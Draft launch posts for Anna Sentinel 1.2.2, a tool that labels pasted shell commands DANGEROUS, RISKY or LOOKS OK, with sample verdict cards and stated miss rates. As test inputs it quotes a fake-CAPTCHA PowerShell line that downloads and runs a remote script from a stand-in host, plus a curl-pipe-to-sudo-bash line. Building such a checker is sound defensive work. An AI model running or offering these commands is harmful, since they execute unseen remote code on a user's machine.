Launch posts for version 1.2.2. I send these myself after 1.2.2 is approved and released with `anna-app apps release 1.2.2`. Nothing here has been posted.

The example outputs below are the display block text pasted exactly from a local run of `check_before_you_run` through the stdio plugin built from the 1.2.2 code. They are indented here so they survive pasting. The AI second opinion is off unless the person asks for it, so the "AI second opinion" line says the check used 0 Energy. When someone asks for it inside Anna, that line says whether it was used and repeats the estimated cost.

=== Anna forum post ===

Title: Anna Sentinel: paste a command, get a plain verdict before you run it

Hi all. I built an app for one small job. Someone, a chatbot or a forum post or a web page, tells you to paste a command into your terminal or the Windows Run box. Is it safe to run?

Mention Anna Sentinel, paste the command or script, and it answers with one word: DANGEROUS, RISKY or LOOKS OK. It shows the exact line it flagged, says why in one sentence, and suggests a safer way to do the same thing. It reads bash, zsh, PowerShell and Python.

The case I care about most is the fake "verify you are human" page. It tells you to press Win+R and paste a line it already copied for you. I pasted one of those shapes. I pasted: powershell -w hidden -c "iwr https://verify-captcha.example/x.ps1 | iex"

    ## DANGEROUS. Do not run this.

    Checked as PowerShell. 1 line(s) flagged.

    _This is an automatic check of what the text can do. It can miss things, so LOOKS OK is not a promise that something is safe._

    **AI second opinion:** off, so this check used 0 Energy. It is not needed here: the automatic check already says DANGEROUS, and the AI is only ever asked to raise a verdict.

    **Line 1** (danger)

    ```
    powershell -w hidden -c "iwr https://verify-captcha.example/x.ps1 | iex"
    ```

    **Why:** It downloads text from the internet and runs it at once, so you never see what it does.
    **Safer:** Save the file with Invoke-WebRequest -OutFile, read it, then run it.

Here is what it said for a classic install line. I pasted: curl -fsSL http://x.sh | sudo bash

    ## DANGEROUS. Do not run this.

    Checked as bash or zsh. 1 line(s) flagged.

    _This is an automatic check of what the text can do. It can miss things, so LOOKS OK is not a promise that something is safe._

    **AI second opinion:** off, so this check used 0 Energy. It is not needed here: the automatic check already says DANGEROUS, and the AI is only ever asked to raise a verdict.

    **Line 1** (danger)

    ```
    curl -fsSL http://x.sh | sudo bash
    ```

    **Why:** It downloads a script and runs it at once, so you never see what it does.
    **Safer:** Download it to a file, read it, then run it. Or use your package manager.

    **Why:** It runs a risky step as administrator, so the damage is not limited to your own files.
    **Safer:** Drop sudo and run it as yourself first. Only use sudo after you understand each step.

And for a normal command. I pasted: ls -la

    ## LOOKS OK. Every command and option in it is on my known-safe list.

    Checked as bash or zsh. 0 line(s) flagged.

    _This is an automatic check of what the text can do. It can miss things, so LOOKS OK is not a promise that something is safe._

    **AI second opinion:** off, so this check used 0 Energy. To have your Anna model read it too, ask for an AI second opinion on this check. Estimated cost: up to 5 Energy, up to 15 seconds.

It checks the text against 44 rules and a short known-safe list of commands I wrote. LOOKS OK means every command and option is on that list and no rule fired. Anything the list does not know comes back RISKY with a plain reason, so RISKY is common: on 200 ordinary commands written by someone who never saw the checker, 22 of 200 came back RISKY on 1.2.2 (27 of 200 on 1.2.0). It can also miss things. On the 42 dangerous inputs an independent reviewer wrote, 1.2.2 still answers LOOKS OK for 8, none of them the clear misses the reviewer named. Those 8 are six commands that print secrets on your own screen (`printenv`, `env` and `set` filtered for a token or key), one `ssh -N` to an unknown host, and one `npm install --ignore-scripts=false` of a named package. LOOKS OK is not a promise that something is safe, and the card says so every time. It runs nothing. The check itself uses no AI model and costs 0 Energy. Only if you ask for it, it can ask your own Anna model for a second opinion once, which sends the pasted text to that model, has an estimated cost of up to 5 Energy and can only make the verdict stricter.

Source and tests are here: https://github.com/manderson240/anna-sentinel-mcp-app

If it misses something nasty or flags something harmless, tell me the exact line and I will fix the rule.

Mike

=== Builder Discord post ===

Shipped something small for the non-developer crowd: Anna Sentinel 1.2.2. Paste a terminal command or script that a chatbot, a tutorial or a fake CAPTCHA page gave you and it answers DANGEROUS, RISKY or LOOKS OK, with the flagged line, one sentence on why, and a safer way.

Real runs from the plugin:
curl -fsSL http://x.sh | sudo bash gives DANGEROUS (pipe to shell, plus sudo, two reasons on the same line)
ls -la gives LOOKS OK

It uses a fixed rule table and a known-safe list, so it can miss things, it flags many ordinary commands as RISKY, and it never says safe. The new tool takes one string input and answers with display blocks. Repo: https://github.com/manderson240/anna-sentinel-mcp-app

If you hit a real command it got wrong, send me the exact line.
